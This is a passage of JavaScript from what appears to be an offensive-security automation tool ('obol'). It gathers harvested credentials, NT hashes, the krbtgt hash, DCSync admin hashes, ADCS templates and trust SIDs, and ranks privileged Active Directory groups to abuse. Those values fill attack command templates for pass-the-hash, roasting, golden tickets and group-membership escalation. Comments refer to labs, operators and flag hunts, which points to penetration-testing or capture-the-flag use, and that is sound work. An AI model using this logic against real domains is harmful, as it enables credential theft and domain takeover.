          var nhm = rankedCreds[c].nthash || rankedCreds[c].hash;
          if (nhm) ctx.nthash = nhm;
        }
        if (!ctx.domain && rankedCreds[c].domain && String(rankedCreds[c].domain).trim() !== '.') ctx.domain = rankedCreds[c].domain;
        break;
      }
    } else if (rankedCreds.length) {
      var c0 = rankedCreds[0];
      if (c0.user) ctx.user = c0.user;
      if ((c0.password || c0.secret) && !ctx.password) ctx.password = c0.password || c0.secret;
      var nh0 = c0.nthash || c0.hash;
      if (nh0 && !ctx.nthash) ctx.nthash = nh0;
      if (c0.domain && String(c0.domain).trim() !== '.' && !ctx.domain) ctx.domain = c0.domain;
    }
    }
    if (!ctx.password && !ctx.nthash && !isExplicitAnon) {
      var ulSecrets = fvals('credential.password').concat(fvals('credential.available')).concat(fvals('credential.plaintext'));
      if (resolved && Array.isArray(resolved.allScopedFacts)) {
        resolved.allScopedFacts.forEach(function (sf) {
          if (sf && sf.state === 'supported' && /^credential\.(?:password|available|plaintext)$/.test(sf.kind) && sf.value) {
            ulSecrets.push(sf.value);
          }
        });
      }
      for (var uli = 0; uli < ulSecrets.length; uli++) {
        var ulv = ulSecrets[uli];
        if (!ulv || ulv.user || ulv.username) continue;
        var ulPw = ulv.password != null ? String(ulv.password) : (ulv.secret != null ? String(ulv.secret) : '');
        if (ulPw) {
          ctx.password = ulPw;
          break;
        }
      }
    }
    if (!ctx.user) {
      if (!isExplicitAnon && !ctx.password && !ctx.nthash) {
        var valUsers = [];
        if (!resolved) {
          fvals('credential.validated').forEach(function (vv) {
            var vu = vv && (vv.user || vv.username || vv.principal);
            if (vu) valUsers.push(String(vu).replace(/^.*\\/, '').split('@')[0].trim());
          });
        } else if (!resolved.credentialId && Array.isArray(resolved.allScopedFacts)) {
          resolved.allScopedFacts.forEach(function (af) {
            if (!af || af.state !== 'supported' || af.kind !== 'credential.validated' || !af.value) return;
            var av = af.value;
            if (av.password || av.secret || av.nthash || av.hash) return;
            var au = av.user || av.username || av.principal;
            if (au) valUsers.push(String(au).replace(/^.*\\/, '').split('@')[0].trim());
          });
        }
        fvals('db.session').forEach(function (dv) {
          var du = dv && (dv.user || dv.username || dv.principal);
          if (du) valUsers.push(String(du).replace(/^.*\\/, '').split('@')[0].trim());
        });
        for (var vui = 0; vui < valUsers.length; vui++) {
          if (valUsers[vui] && !/^(?:anonymous|guest)$/i.test(valUsers[vui])) {
            ctx.user = valUsers[vui];
            break;
          }
        }
      }
    }
    if (!ctx.user && !(resolved && resolved.credentialId && resolved.user) && !isExplicitAnon) {
      var fhList = fvals('foothold.linux').concat(fvals('foothold.windows'));
      for (var fi = 0; fi < fhList.length; fi++) {
        var fu = fhList[fi] && (fhList[fi].user || fhList[fi].identity || fhList[fi].username);
        if (fu) {
          var cleanFu = String(fu).replace(/^.*\\/, '').split('@')[0].trim();
          if (cleanFu && !ctx.password && !/^(?:www|www-data|apache|nginx|http|httpd|tomcat|irc|ircd|nobody|daemon|guest|nt authority|system|local service|network service|iusr|iis apppool)$/i.test(cleanFu)) {
            ctx.user = cleanFu;
            break;
          }
        }
      }
      var actIdForRef = opts && opts.action && opts.action.id;
      var refSvc = (actIdForRef === 'usermin-auth-rce' || actIdForRef === 'vestacp-auth-rce' || actIdForRef === 'validate-web-panel') ? 'web'
        : ((actIdForRef === 'linux-remote-exec' || actIdForRef === 'ssh-key-login') ? 'ssh' : '');
      var refPool = (facts && Array.isArray(facts.facts) ? facts.facts : [])
        .concat((resolved && Array.isArray(resolved.allScopedFacts)) ? resolved.allScopedFacts : []);
      var refutedByUser = Object.create(null), acceptedByUser = Object.create(null);
      refPool.forEach(function (rf) {
        if (!rf || !rf.value) return;
        if (ctx.target && rf.scope && rf.scope.indexOf('host:') === 0 && rf.scope !== 'host:target' && rf.scope !== ('host:' + ctx.target)) return;
        var rfu = String(rf.value.user || rf.value.username || rf.value.principal || '').replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
        if (!rfu) return;
        var rSvc = String(rf.value.service || '').toLowerCase();
        if (rf.state === 'refuted' && rf.kind === 'credential.validation') {
          if (!refSvc || !rSvc || rSvc === refSvc) refutedByUser[rfu] = true;
        } else if (rf.state === 'supported' && (/^(?:web|ssh|ftp|smb|winrm|rdp|ldap|mssql)\.authenticated$/.test(rf.kind || '') || (rf.kind === 'credential.validated' && rf.value.outcome !== 'rejected'))) {
          if (!refSvc || !rSvc || rSvc === refSvc || rf.kind === (refSvc + '.authenticated')) acceptedByUser[rfu] = true;
        }
      });
      function _isUserRefuted(uStr) {
        var ul = String(uStr || '').replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
        return !!(ul && refutedByUser[ul] && !acceptedByUser[ul]);
      }
      if (!ctx.user) {
        var huVals = fvals('host.users').concat(fvals('host.user')).concat(fvals('smtp.users')).concat(fvals('web.users'));
        var fallbackHu = '';
        for (var hui = 0; hui < huVals.length; hui++) {
          var huv = huVals[hui] || {};
          var uArr = Array.isArray(huv.users) ? huv.users : [huv.user || huv.username || huv.name || ''];
          for (var uai = 0; uai < uArr.length; uai++) {
            var uRaw = uArr[uai] && typeof uArr[uai] === 'object' ? (uArr[uai].user || uArr[uai].username || uArr[uai].name || '') : uArr[uai];
            var uClean = String(uRaw || '').replace(/^.*\\/, '').split('@')[0].trim();
            if (uClean && !/^(?:root|daemon|bin|sys|sync|games|man|lp|mail|news|uucp|proxy|www|www-data|apache|nginx|http|httpd|tomcat|backup|list|irc|ircd|gnats|nobody|systemd-[\w-]+|messagebus|sshd|tss|_[\w-]+|nt authority|system|local service|network service|defaultaccount|wdagutilityaccount|guest|krbtgt)$/i.test(uClean)) {
              if (_isUserRefuted(uClean)) {
                if (!fallbackHu) fallbackHu = uClean;
                continue;
              }
              ctx.user = uClean;
              break;
            }
          }
          if (ctx.user) break;
        }
        if (!ctx.user && fallbackHu) ctx.user = fallbackHu;
      }
      if (!ctx.user || (!ctx.password && !ctx.nthash)) {
        var candVals = fvals('credential.candidate');
        var nonRefCands = candVals.filter(function (cdv) {
          var cu = cdv && String(cdv.user || cdv.username || '').replace(/^.*\\/, '').split('@')[0].trim();
          return cu && !_isUserRefuted(cu);
        });
        var activeCandPool = nonRefCands.length ? nonRefCands : candVals;
        if (nonRefCands.length && ctx.user && _isUserRefuted(ctx.user)) ctx.user = '';
        for (var cdi = 0; cdi < activeCandPool.length; cdi++) {
          var cdv = activeCandPool[cdi] || {};
          var cdClean = String(cdv.user || cdv.username || '').replace(/^.*\\/, '').split('@')[0].trim();
          var cdPw = String(cdv.password || cdv.secret || '').trim();
          if (cdClean && !/^(?:anonymous|guest|unknown|user|username|<user>)$/i.test(cdClean) && (!ctx.user || (cdPw && !ctx.password && !ctx.nthash))) {
            ctx.user = cdClean;
          }
          if (!ctx.password && !ctx.nthash && cdPw && (!ctx.user || !cdClean || cdClean.toLowerCase() === String(ctx.user).toLowerCase())) {
            ctx.password = cdPw;
          }
          if (ctx.user && (ctx.password || ctx.nthash)) break;
        }
        if (!ctx.user) {
          for (var fi2 = 0; fi2 < fhList.length; fi2++) {
            var fu2 = fhList[fi2] && (fhList[fi2].user || fhList[fi2].identity || fhList[fi2].username);
            var cleanFu2 = fu2 ? String(fu2).replace(/^.*\\/, '').split('@')[0].trim() : '';
            if (cleanFu2) { ctx.user = cleanFu2; break; }
          }
        }
      }
    }
    if (!ctx.user && opts && opts.action && (opts.action.id === 'asrep-roast' || opts.action.id === 'kerberoast')) {
      if (opts.action.id === 'kerberoast') {
        var asrepFacts = fvals('hash.asrep');
        for (var ari = 0; ari < asrepFacts.length; ari++) {
          var arv = asrepFacts[ari] || {};
          var arUser = arv.user || (Array.isArray(arv.users) && arv.users[0]) || '';
          if (!arUser) {
            var arHashes = Array.isArray(arv.hashes) ? arv.hashes : (arv.hash ? [arv.hash] : []);
            for (var ahi = 0; ahi < arHashes.length; ahi++) {
              var ahm = /\$krb5asrep\$(?:\d+\$)?([^$:@\s]+)(?:@[^$:\s]+)?[:$]/i.exec(String(arHashes[ahi] || ''));
              if (ahm && ahm[1]) { arUser = ahm[1]; break; }
            }
          }
          if (arUser) {
            ctx.user = String(arUser).replace(/^.*\\/, '').split('@')[0].trim();
            if (ctx.user) break;
          }
        }
      }
      if (!ctx.user) {
        var cands = fvals('credential.candidate');
        for (var ci = 0; ci < cands.length; ci++) {
          if (cands[ci] && (cands[ci].kind === 'asrep_roastable' || cands[ci].kind === 'asrep_hash') && cands[ci].user) {
            ctx.user = String(cands[ci].user).replace(/^.*\\/, '').split('@')[0].trim();
            if (ctx.user) break;
          }
        }
      }
      if (!ctx.user) {
        var uls = fvals('ad.user_list');
        for (var ui = 0; ui < uls.length; ui++) {
          if (uls[ui] && Array.isArray(uls[ui].asrep_users) && uls[ui].asrep_users.length) {
            ctx.user = String(uls[ui].asrep_users[0]).trim();
            break;
          }
        }
      }
    }

    // krbtgt key for golden-ticket forging - the DEDICATED krbtgt NT hash from a DCSync/NTDS dump, NEVER
    // the first credential's hash (forging with the wrong key silently produces an unusable ticket).
    if (!ctx.krbtgt_hash) {
      var kt = firstVal(facts, 'hash.krbtgt');
      if (kt && kt.nthash) ctx.krbtgt_hash = kt.nthash;
    }

    // Resolve admin hash aliases from the command's scoped material. A resolved
    // context contains only the selected credential, so these aliases never
    // silently switch away from the account the operator chose.
    if (!ctx.dahash) {
      var avs = fvals('credential.available');
      for (var ai = 0; ai < avs.length; ai++) {
        var v = avs[ai];
        if (v && v.method === 'dcsync' && (v.nthash || v.hash)) {
          ctx.dahash = v.nthash || v.hash;
          ctx.dauser = v.user || 'Administrator';
          if (!ctx.domain && v.domain) ctx.domain = v.domain;
          break;
        }
      }
      if (!ctx.dahash) {
        for (var ai2 = 0; ai2 < avs.length; ai2++) {
          var v2 = avs[ai2];
          if (v2 && (v2.nthash || v2.hash) && String(v2.user || '').toLowerCase() === 'administrator') {
            ctx.dahash = v2.nthash || v2.hash;
            ctx.dauser = v2.user || 'Administrator';
            if (!ctx.domain && v2.domain) ctx.domain = v2.domain;
            break;
          }
        }
      }
      if (!ctx.dahash && !(facts && facts._resolvedContext && facts._resolvedContext.credentialId)) {
        var ntFacts = fvals('hash.ntlm'), ntEntries = [];
        for (var ntf = 0; ntf < ntFacts.length; ntf++) {
          var fv = ntFacts[ntf] || {};
          if (Array.isArray(fv.entries)) {
            for (var nte = 0; nte < fv.entries.length; nte++) ntEntries.push(fv.entries[nte]);
          } else {
            ntEntries.push(fv);
          }
        }
        for (var nt = 0; nt < ntEntries.length; nt++) {
          var ntVal = ntEntries[nt] || {};
          var ntUser = String(ntVal.user || '');
          var isAdminNt = ntVal.rid === 500 || ntUser.toLowerCase() === 'administrator';
          if (!isAdminNt) continue;
          if ((ntVal.nt || ntVal.nthash || ntVal.hash)) {
            ctx.dahash = ntVal.nt || ntVal.nthash || ntVal.hash;
            ctx.dauser = ntUser || 'Administrator';
            if (!ctx.domain && ntVal.domain) ctx.domain = ntVal.domain;
            break;
          }
        }
      }
    }
    if (!ctx.password && !ctx.nthash && !isExplicitAnon && !(facts && facts._resolvedContext && facts._resolvedContext.credentialId)) {
      var rawNtList = fvals('credential.ntlm_hash').concat(fvals('hash.ntlm')), flatNt = [];
      for (var rni = 0; rni < rawNtList.length; rni++) {
        var rnv = rawNtList[rni] || {};
        if (Array.isArray(rnv.entries)) {
          for (var rne = 0; rne < rnv.entries.length; rne++) flatNt.push(rnv.entries[rne]);
        } else {
          flatNt.push(rnv);
        }
      }
      var pickedNt = null;
      for (var fni = 0; fni < flatNt.length; fni++) {
        var fnv = flatNt[fni] || {};
        var fnHash = String(fnv.nthash || fnv.nt || fnv.hash || '').trim();
        if (!fnHash || /^31d6cfe0d16ae931b73c59d7e0c089c0$/i.test(fnHash)) continue;
        var fnUser = String(fnv.user || fnv.username || '').trim();
        if (/^(?:guest|defaultaccount|wdagutilityaccount|krbtgt)$/i.test(fnUser) || /\$$/.test(fnUser)) continue;
        if (ctx.user && fnUser && fnUser.toLowerCase() === String(ctx.user).toLowerCase()) { pickedNt = fnv; break; }
        if (!pickedNt || fnv.rid === 500 || /^administrator$/i.test(fnUser)) pickedNt = fnv;
      }
      if (pickedNt) {
        ctx.nthash = String(pickedNt.nthash || pickedNt.nt || pickedNt.hash || '').trim();
        if (!ctx.user && (pickedNt.user || pickedNt.username)) ctx.user = String(pickedNt.user || pickedNt.username).trim();
        if (!ctx.domain && pickedNt.domain) ctx.domain = pickedNt.domain;
      }
    }

    // ADCS ca/template/pfx (prefer confirmed vulnerable entries with .esc + .ca + .template)
    var adcsVals = fvals('adcs.vulnerable');
    if (adcsVals && adcsVals.length) {
      var bestAdcs = null, bestAdcsScore = -1;
      for (var avi = 0; avi < adcsVals.length; avi++) {
        var avItem = adcsVals[avi];
        if (!avItem) continue;
        var hasEsc = Array.isArray(avItem.esc) && avItem.esc.length > 0;
        var hasCa = !!(avItem.ca || (avItem.cas && avItem.cas[0]));
        var hasTmpl = !!(avItem.template || (avItem.templates && avItem.templates[0]));
        var aSc = (hasEsc ? 10 : 0) + (hasTmpl ? 4 : 0) + (hasCa ? 2 : 0);
        if (aSc > bestAdcsScore) { bestAdcsScore = aSc; bestAdcs = avItem; }
      }
      if (bestAdcs) {
        var caVal = bestAdcs.ca || (bestAdcs.cas && bestAdcs.cas[0]) || '';
        if (caVal && !ctx.ca_name) ctx.ca_name = caVal;
        var tmplVal = bestAdcs.template || (bestAdcs.templates && bestAdcs.templates[0]) || '';
        if (tmplVal && !ctx.template) ctx.template = tmplVal;
      }
    }
    var certs = fvals('credential.certificate');
    for (var ci = 0; ci < certs.length; ci++) {
      var pfxFile = certs[ci].pfx || (certs[ci].files && certs[ci].files[0]);
      if (pfxFile) { ctx.pfx = pfxFile; break; }
    }

    // DC identity
    if (!ctx.dc_netbios || !ctx.dc_account) {
      var dcName = '';
      var dcCands = fvals('ad.dc_candidate').concat(fvals('ad.dc_discovered'));
      for (var d = 0; d < dcCands.length; d++) {
        dcName = dcCands[d].name || dcCands[d].hostname || dcCands[d].netbios || dcCands[d].fqdn || '';
        if (dcName) break;
      }
      if (!dcName) {
        var hns = scopedValues(facts, 'host.hostname', tgt);
        for (var h = 0; h < hns.length; h++) { dcName = hns[h].name || hns[h].hostname || ''; if (dcName) break; }
      }
      if (dcName) {
        var short = String(dcName).replace(/\$$/, '').split('.')[0];
        if (!ctx.dc_netbios) ctx.dc_netbios = short;
        if (!ctx.dc_account) ctx.dc_account = short + '$';
      }
    }
    if (!ctx.hostname) {
      var hnList = fvals('host.hostname');
      for (var hi = 0; hi < hnList.length; hi++) {
        var hnVal = hnList[hi] && (hnList[hi].name || hnList[hi].hostname);
        if (hnVal) { ctx.hostname = hnVal; break; }
      }
      if (!ctx.hostname) {
        var dcList = fvals('ad.dc_candidate').concat(fvals('ad.dc_discovered'));
        for (var di = 0; di < dcList.length; di++) {
          var dcVal = dcList[di] && (dcList[di].name || dcList[di].hostname || dcList[di].netbios || dcList[di].fqdn);
          if (dcVal) { ctx.hostname = dcVal; break; }
        }
      }
    }
    if (!ctx.dc_fqdn) {
      var fqList = fvals('host.fqdn').concat(fvals('ad.dc_discovered')).concat(fvals('ad.dc_candidate'));
      for (var fqi = 0; fqi < fqList.length; fqi++) {
        var fqCand = fqList[fqi] && (fqList[fqi].fqdn || (fqList[fqi].hostname && fqList[fqi].hostname.indexOf('.') >= 0 ? fqList[fqi].hostname : ''));
        if (fqCand) { ctx.dc_fqdn = fqCand; break; }
      }
      if (!ctx.dc_fqdn && ctx.hostname && ctx.domain) {
        ctx.dc_fqdn = (ctx.hostname.indexOf('.') >= 0) ? ctx.hostname : (ctx.hostname + '.' + ctx.domain);
      }
    }

    // domain SID and cross-trust forest-root / extra-SID derivation
    var engAllFacts = ((resolved && resolved.engagement && resolved.engagement.facts) || (opts && opts.engagement && opts.engagement.facts) || []);
    var localFactArr = (facts && Array.isArray(facts.facts)) ? facts.facts : (Array.isArray(facts) ? facts : []);
    var combinedSidFacts = localFactArr.concat(engAllFacts);
    var curDomLower = String(ctx.domain || '').trim().toLowerCase().replace(/\.$/, '');
    var sids = fvals('ad.domain_sid');
    if (!ctx.domain_sid) {
      for (var s0 = 0; s0 < sids.length; s0++) {
        var sv0 = sids[s0] || {};
        var sd0 = String(sv0.domain || sv0.name || '').trim().toLowerCase().replace(/\.$/, '');
        if (sv0.sid && curDomLower && sd0 && sd0 === curDomLower) { ctx.domain_sid = String(sv0.sid).trim(); break; }
      }
      if (!ctx.domain_sid) {
        for (var s = 0; s < sids.length; s++) { if (sids[s] && sids[s].sid) { ctx.domain_sid = String(sids[s].sid).trim(); break; } }
      }
    }
    if (!ctx.forest_root_sid || !ctx.extra_sid) {
      var sidByDom = {};
      var hostDomMap = {};
      for (var hdi = 0; hdi < combinedSidFacts.length; hdi++) {
        var hdf = combinedSidFacts[hdi];
        if (!hdf || (hdf.state && hdf.state !== 'supported')) continue;
        var hdSc = String(hdf.scope || '');
        var hdv = hdf.value || {};
        if (/^host:/i.test(hdSc)) {
          var hdName = '';
          if ((hdf.kind === 'ad.domain_known' || hdf.kind === 'host.domain') && (hdv.domain || hdv.name)) hdName = String(hdv.domain || hdv.name);
          else if (hdf.kind === 'host.fqdn' && String(hdv.fqdn || hdv.name || '').indexOf('.') > 0) hdName = String(hdv.fqdn || hdv.name).split('.').slice(1).join('.');
          if (hdName) hostDomMap[hdSc.toLowerCase()] = hdName.trim().toLowerCase().replace(/\.$/, '');
        }
      }
      var otherSids = [];
      for (var csi = 0; csi < combinedSidFacts.length; csi++) {
        var csf = combinedSidFacts[csi];
        if (!csf || csf.kind !== 'ad.domain_sid' || (csf.state && csf.state !== 'supported')) continue;
        var csv = csf.value || {};
        var rawSid = String(csv.sid || '').trim().replace(/-519$/i, '');
        if (!/^S-1-5-21-\d+-\d+-\d+$/i.test(rawSid)) continue;
        var csSc = String(csf.scope || '');
        var csDom = String(csv.domain || csv.name || (/^domain:/i.test(csSc) ? csSc.slice(7) : (hostDomMap[csSc.toLowerCase()] || ''))).trim().toLowerCase().replace(/\.$/, '');
        if (csDom && !sidByDom[csDom]) sidByDom[csDom] = rawSid;
        if (!ctx.domain_sid || rawSid.toLowerCase() !== String(ctx.domain_sid).toLowerCase()) {
          otherSids.push({ domain: csDom, sid: rawSid });
        }
      }
      var foundRootSid = '';
      var candidateTrustDoms = [];
      var parentSuffix = (curDomLower && curDomLower.split('.').length >= 3) ? curDomLower.split('.').slice(1).join('.') : '';
      if (parentSuffix) candidateTrustDoms.push(parentSuffix);
      var hasTrustFact = false;
      for (var cti = 0; cti < combinedSidFacts.length; cti++) {
        var ctf = combinedSidFacts[cti];
        if (!ctf || ctf.kind !== 'ad.trusts' || (ctf.state && ctf.state !== 'supported')) continue;
        hasTrustFact = true;
        var tv = ctf.value || {};
        var directSid = String(tv.forest_root_sid || tv.parent_sid || tv.trusted_sid || tv.target_sid || '').trim().replace(/-519$/i, '');
        if (/^S-1-5-21-\d+-\d+-\d+$/i.test(directSid) && (!ctx.domain_sid || directSid.toLowerCase() !== String(ctx.domain_sid).toLowerCase())) {
          foundRootSid = directSid;
          break;
        }
        [tv.forest_root, tv.parent_domain, tv.trusted_domain, tv.target_domain].forEach(function (dn) {
          var cleanDn = String(dn || '').trim().toLowerCase().replace(/\.$/, '');
          if (cleanDn && cleanDn !== curDomLower && candidateTrustDoms.indexOf(cleanDn) < 0) candidateTrustDoms.push(cleanDn);
        });
        if (Array.isArray(tv.trusts)) {
          for (var tri = 0; tri < tv.trusts.length; tri++) {
            var tr = tv.trusts[tri] || {};
            var trDom = String(tr.target_domain || tr.TargetDomainName || tr.domain || tr.name || '').trim().toLowerCase().replace(/\.$/, '');
            var trSid = String(tr.target_sid || tr.DomainSid || tr.domain_sid || tr.sid || '').trim().replace(/-519$/i, '');
            if (trDom && trSid && /^S-1-5-21-\d+-\d+-\d+$/i.test(trSid) && !sidByDom[trDom]) sidByDom[trDom] = trSid;
            if (trDom && trDom !== curDomLower) {
              if (parentSuffix && trDom === parentSuffix) candidateTrustDoms.unshift(trDom);
              else if (candidateTrustDoms.indexOf(trDom) < 0) candidateTrustDoms.push(trDom);
            } else if (!trDom && /^S-1-5-21-\d+-\d+-\d+$/i.test(trSid) && (!ctx.domain_sid || trSid.toLowerCase() !== String(ctx.domain_sid).toLowerCase())) {
              foundRootSid = foundRootSid || trSid;
            }
          }
        }
        if (Array.isArray(tv.domains)) {
          tv.domains.forEach(function (dn2) {
            var cleanDn2 = String(dn2 || '').trim().toLowerCase().replace(/\.$/, '');
            if (cleanDn2 && cleanDn2 !== curDomLower) {
              if (parentSuffix && cleanDn2 === parentSuffix) candidateTrustDoms.unshift(cleanDn2);
              else if (candidateTrustDoms.indexOf(cleanDn2) < 0) candidateTrustDoms.push(cleanDn2);
            }
          });
        }
      }
      if (!foundRootSid) {
        for (var cdi = 0; cdi < candidateTrustDoms.length; cdi++) {
          var candDom = candidateTrustDoms[cdi];
          if (candDom && sidByDom[candDom] && (!ctx.domain_sid || sidByDom[candDom].toLowerCase() !== String(ctx.domain_sid).toLowerCase())) {
            foundRootSid = sidByDom[candDom];
            break;
          }
        }
      }
      if (!foundRootSid && hasTrustFact && otherSids.length === 1) {
        foundRootSid = otherSids[0].sid;
      }
      if (foundRootSid && !ctx.forest_root_sid) ctx.forest_root_sid = foundRootSid;
      if (ctx.forest_root_sid && !ctx.extra_sid) ctx.extra_sid = String(ctx.forest_root_sid).replace(/-519$/i, '') + '-519';
    }

    // BloodHound cash-in tokens from attack path hops (advancing past already-joined groups)
    var paths = fvals('ad.attack_paths');
    var joinedSet = {};
    var joinedByLower = {};
    var lastJoinedGroup = '';
    fvals('ad.group_joined').forEach(function (jv) {
      if (jv && jv.group) {
        var gClean = String(jv.group).split('@')[0].trim();
        if (gClean) {
          var gl = gClean.toLowerCase();
          joinedSet[gl] = 1;
          joinedByLower[gl] = gClean;
          lastJoinedGroup = gClean;
        }
      }
    });
    for (var p = 0; p < paths.length; p++) {
      var pHops = Array.isArray(paths[p].path) ? paths[p].path : [];
      var fa = paths[p].first_action || {};
      var faTgt = String(fa.target || '').split('@')[0].trim();
      var chosenGroup = '';
      var chosenSam = '';
      for (var hi = 0; hi < pHops.length; hi++) {
        var hop = pHops[hi];
        if (!hop || /^memberof$/i.test(String(hop.edge || ''))) continue;
        var hShort = String(hop.to || '').split('@')[0].trim();
        if (!hShort) continue;
        var isGrpHop = /group/i.test(String(hop.to_kind || '')) || /^add(?:member|self)$/i.test(String(hop.edge || ''));
        if (!isGrpHop && !hop.to_kind && !/^getchanges/i.test(String(hop.edge || ''))) {
          var domPart = String(hop.to || '').indexOf('@') >= 0 ? String(hop.to).split('@')[1].trim() : '';
          if ((!domPart || hShort.toLowerCase() !== domPart.toLowerCase()) && hShort.indexOf('.') < 0) isGrpHop = true;
        }
        if (isGrpHop) {
          if (!chosenGroup && !joinedSet[hShort.toLowerCase()]) chosenGroup = hShort;
          if (!chosenSam && !joinedSet[hShort.toLowerCase()]) chosenSam = hShort;
        } else if (!chosenSam) {
          chosenSam = hShort;
        }
      }
      if (!chosenGroup && faTgt && fa.kind !== 'domain' && (!ctx.domain || faTgt.toLowerCase() !== String(ctx.domain).toLowerCase())) {
        chosenGroup = faTgt;
      }
      if (!chosenSam && faTgt) chosenSam = faTgt;
      if (chosenGroup || chosenSam) {
        if (chosenGroup && !ctx.group) ctx.group = chosenGroup;
        if (chosenSam && !ctx.target_sam) ctx.target_sam = chosenSam;
        break;
      }
    }
    // ...and, when BloodHound wasn't run, from a bloodyAD `get writable` lead (ad.acl_lead). obol does NOT
    // guess which single group is the winner (that would hard-code one lab's path): it ranks the abusable
    // groups the lead actually shows and lets the operator try them until one unlocks with evidence.
    //   {{group}}                - the top-ranked candidate to try first (a starting point, not the answer)
    //   {{abuse_groups_quoted}}  - every reasonable candidate, quoted & space-joined, for a ONE-SHOT sweep
    //                              (`for g in {{abuse_groups_quoted}}; do add groupMember "$g" ...`)
    // Ranking is try-order only; whichever add actually sticks (and then unlocks DCSync) is the real path.
    if (ctx.group === undefined || ctx.target_sam === undefined || ctx.abuse_groups_quoted === undefined) {
      // The standard high-value AD groups, in the order worth trying: direct-DA first, then the groups
      // whose membership yields domain control (WriteDACL->DCSync, SeBackup, service install, DLL-on-DC).
      var ABUSE_PRIORITY = ['domain admins', 'enterprise admins', 'administrators',
        'exchange windows permissions', 'account operators', 'organization management',
        'backup operators', 'server operators', 'dnsadmins', 'print operators',
        'group policy creator owners', 'key admins', 'enterprise key admins'];
      var aclLeads = fvals('ad.acl_lead');
      var leadTargets = [];
      var knownUsersNorm = {};
      function _markKnownUser(u) {
        var un = String(u || '').toLowerCase().replace(/^.*[\\/]/, '').replace(/@.*$/, '').replace(/[._-]+/g, ' ').replace(/\s+/g, ' ').trim();
        if (un && un !== 'administrator' && un !== 'admin') knownUsersNorm[un] = 1;
      }
      if (ctx.user) _markKnownUser(ctx.user);
      fvals('credential.available').concat(fvals('credential.validated')).forEach(function (cv) {
        if (cv) _markKnownUser(cv.user || cv.username || cv.principal);
      });
      fvals('ad.user_list').forEach(function (uv) {
        var uArr = (uv && (Array.isArray(uv.users) ? uv.users : (Array.isArray(uv.user_list) ? uv.user_list : []))) || [];
        uArr.forEach(function (u) { if (u) _markKnownUser(u); });
      });
      var builtinUnownedGroupRe = /^(?:domain admins|enterprise admins|schema admins|administrators|account operators|key admins|enterprise key admins|cert publishers|group policy creator owners|enterprise domain controllers|domain controllers|read-only domain controllers|enterprise read-only domain controllers|cloneable domain controllers|ras and ias servers)$/i;
      var sawGroupRightLead = false;
      aclLeads.forEach(function (v) {
        if (!v) return;
        if (v.principal) {
          var pClean = String(v.principal || '').replace(/@.*$/, '').trim();
          var pNorm = pClean.toLowerCase().replace(/[._-]+/g, ' ').replace(/\s+/g, ' ').trim();
          if (builtinUnownedGroupRe.test(pClean) && !joinedSet[pClean.toLowerCase()] && !knownUsersNorm[pNorm]) return;
        }
        var rList = Array.isArray(v.rights) ? v.rights : ((v.right || v.edge) ? [v.right || v.edge] : []);
        var hasGroupRight = !rList.length || rList.some(function (r) {
          return /^(?:WriteMembers|AddMember|AddSelf|GenericAll|GenericWrite|WriteDACL|WriteOwner|Self|AllExtendedRights)$/i.test(String(r || ''));
        });
        if (!hasGroupRight) return;
        sawGroupRightLead = true;
        var rawLeadTargets = Array.isArray(v.targets) ? v.targets : (v.target ? [v.target] : []);
        rawLeadTargets.forEach(function (tgt) {
          var tn = String(tgt || '').toLowerCase().replace(/@.*$/, '').replace(/[._-]+/g, ' ').replace(/\s+/g, ' ').trim();
          if (tgt && !knownUsersNorm[tn] && leadTargets.indexOf(tgt) < 0) leadTargets.push(tgt);
        });
      });
      var knownComputers = { 'the domain object': 1 };
      fvals('ad.computer_list').forEach(function (cv) {
        ((cv && cv.computers) || []).forEach(function (c) {
          var base = String(c || '').replace(/\$$/, '').split('.')[0].toLowerCase();
          if (base) knownComputers[base] = 1;
        });
      });
      if (ctx.dc_netbios) knownComputers[String(ctx.dc_netbios).toLowerCase()] = 1;
      if (ctx.hostname) knownComputers[String(ctx.hostname).split('.')[0].toLowerCase()] = 1;
      function _looksLikeComputerTarget(t) {
        var s = String(t || '').trim();
        if (!s) return true;
        var sl = s.toLowerCase();
        var sBase = sl.replace(/\$$/, '').split('.')[0];
        if (knownComputers[sl] || knownComputers[sBase] || s.charAt(s.length - 1) === '$') return true;
        if (/^[A-Z0-9_-]+\d+$/i.test(s.split('.')[0]) && s.indexOf(' ') < 0 && (s.indexOf('.') >= 0 || /^[A-Z0-9_-]+\d+$/.test(s))) return true;
        return false;
      }
      // Candidates = the reasonable, known-abusable groups the lead shows, in priority order, followed by
      // any custom domain groups discovered by `get writable` or BloodHound.
      var lowerSet = {};
      leadTargets.forEach(function (t) { lowerSet[String(t).toLowerCase()] = t; });
      var candidates = [], seenCand = {};
      function _pushCand(g) {
        var gl = String(g || '').toLowerCase();
        if (gl && !seenCand[gl]) { seenCand[gl] = 1; candidates.push(g); }
      }
      if (ctx.group && !joinedSet[String(ctx.group).toLowerCase()]) _pushCand(ctx.group);
      ABUSE_PRIORITY.forEach(function (g) { if (lowerSet[g] && !joinedSet[g]) _pushCand(lowerSet[g]); });
      leadTargets.forEach(function (t) {
        var tl = String(t || '').toLowerCase();
        if (!seenCand[tl] && !joinedSet[tl] && !_looksLikeComputerTarget(t)) _pushCand(t);
      });
      if (!candidates.length && sawGroupRightLead) {
        candidates = ABUSE_PRIORITY.map(function (g) { return g.replace(/\b\w/g, function (c) { return c.toUpperCase(); }); });
      }
      if (ctx.group === undefined && leadTargets.length) ctx.group = candidates[0] || leadTargets[0] || '';
      if (ctx.target_sam === undefined && leadTargets.length) ctx.target_sam = candidates[0] || leadTargets[0] || '';
      if (ctx.abuse_groups_quoted === undefined && candidates.length) {
        ctx.abuse_groups_quoted = candidates.map(function (g) { return '"' + String(g).replace(/(["\\$`])/g, '\\$1') + '"'; }).join(' ');
      }
    }
    if (ctx.joined_group === undefined) {
      var bestJoined = '';
      var JOINED_PRIORITY = ['domain admins', 'enterprise admins', 'administrators',
        'exchange windows permissions', 'account operators', 'organization management',
        'backup operators', 'server operators', 'dnsadmins', 'print operators',
        'group policy creator owners', 'key admins', 'enterprise key admins'];
      for (var jpi = 0; jpi < JOINED_PRIORITY.length; jpi++) {
        if (joinedByLower[JOINED_PRIORITY[jpi]]) {
          bestJoined = joinedByLower[JOINED_PRIORITY[jpi]];
          break;
        }
      }
      ctx.joined_group = bestJoined || lastJoinedGroup || ctx.group || 'Exchange Windows Permissions';
    }

    // flag-hunt tokens from the engagement profile (which flag names the hunt searches)
    var fc = (OBOL.profile && OBOL.profile.resolveFlagConfig)
      ? OBOL.profile.resolveFlagConfig(opts.profile || {})
